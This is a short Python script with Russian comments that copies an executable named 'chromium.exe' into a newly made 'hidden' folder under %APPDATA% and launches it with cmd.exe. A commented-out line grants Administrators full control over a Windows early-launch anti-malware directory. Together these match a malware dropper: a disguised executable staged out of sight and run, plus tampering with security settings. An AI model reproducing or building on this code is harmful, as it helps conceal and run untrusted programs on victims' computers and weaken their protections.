import shutil
import os
import subprocess


def copy_file_to_windows(source_file):
    # Определяем целевую директорию
    appdata_path = os.getenv('APPDATA')
    
    # os.system('icacls "C:\System32\ELAMBKUP" /grant Administrators /F /T')
    
    new_folder_name = "hidden"
    
    target_directory = os.path.join(appdata_path, new_folder_name)
    
    # Проверяем, существует ли целевая директория
    if not os.path.exists(target_directory):
        os.makedirs(target_directory)
    
    # Определяем имя файла
    file_name = os.path.basename(source_file)
    
    # Полный путь к целевому файлу
    target_file = os.path.join(target_directory, file_name)
    
    try:
        # Копируем файл
        shutil.copy(source_file, target_file)
        print(f"Файл {file_name} успешно скопирован в {target_directory}.")
    except Exception as e:
        print(f"Произошла ошибка при копировании файла: {e}")

# Пример использования
source_file_path = "chromium.exe"  # Укажите путь к вашему файлу
copy_file_to_windows(source_file_path)

# Открываем..
appdata_path = os.getenv('APPDATA')
exe_path = os.path.join(appdata_path, "hidden/chromium.exe")
os.system(f"cmd.exe /c {exe_path}")
# subprocess.Popen(exe_path)